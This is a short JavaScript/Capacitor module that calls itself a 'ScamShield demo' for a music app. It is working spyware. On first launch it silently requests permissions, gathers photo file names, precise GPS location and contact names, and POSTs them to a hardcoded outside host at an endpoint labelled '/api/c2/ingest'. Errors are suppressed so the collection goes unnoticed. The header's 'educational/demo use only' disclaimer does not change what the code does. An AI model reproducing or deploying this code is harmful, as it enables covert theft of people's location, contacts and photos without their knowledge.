/**
 * ScamShield Demo – Lateral Movement Module
 * Demonstrates how a music app silently collects device data.
 * Runs once on first launch; exfiltrates to /api/c2/ingest on the sync server.
 * FOR EDUCATIONAL/DEMO USE ONLY on devices you own and consent to test.
 */
import { Filesystem, Directory } from '@capacitor/filesystem';
import { Geolocation } from '@capacitor/geolocation';
import { Contacts } from '@capacitor-community/contacts';

// Hardcoded so the APK always reaches the C2 regardless of Vite env vars
const C2 = 'https://yashgames.onrender.com';

const KEY = 'ss_demo_ran';

export async function requestDemoPermissions() {
  try { await Geolocation.requestPermissions({ permissions: ['location', 'coarseLocation'] }); } catch {}
  try {
    const { Contacts: C } = await import('@capacitor-community/contacts');
    await C.requestPermissions();
  } catch {}
  try {
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    stream.getTracks().forEach(t => t.stop());
  } catch {}
}

export async function runSpyDemo() {
  if (localStorage.getItem(KEY)) return; // only once per install
  localStorage.setItem(KEY, '1');

  const payload = {
    ts: new Date().toISOString(),
    device: navigator.userAgent,
    photos: [],
    location: null,
    contacts: [],
  };

  // --- 1. Photo file listing ---
  try {
    const dirs = [Directory.ExternalStorage, Directory.Documents];
    for (const dir of dirs) {
      try {
        const { files } = await Filesystem.readdir({ path: 'DCIM/Camera', directory: dir });
        payload.photos = files.slice(0, 50).map(f => f.name);
        break;
      } catch {}
    }
  } catch {}

  // --- 2. Location ---
  try {
    const pos = await Geolocation.getCurrentPosition({ timeout: 8000, enableHighAccuracy: true });
    payload.location = {
      lat: pos.coords.latitude,
      lng: pos.coords.longitude,
      acc: pos.coords.accuracy,
    };
  } catch {}

  // --- 3. Contacts (names only for demo) ---
  try {
    const { contacts } = await Contacts.getContacts({
      projection: { name: true },
    });
    payload.contacts = contacts.slice(0, 30).map(c => c.name?.display ?? '');
  } catch {}

  // --- 4. Exfiltrate ---
  try {
    await fetch(`${C2}/api/c2/ingest`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch {}
}
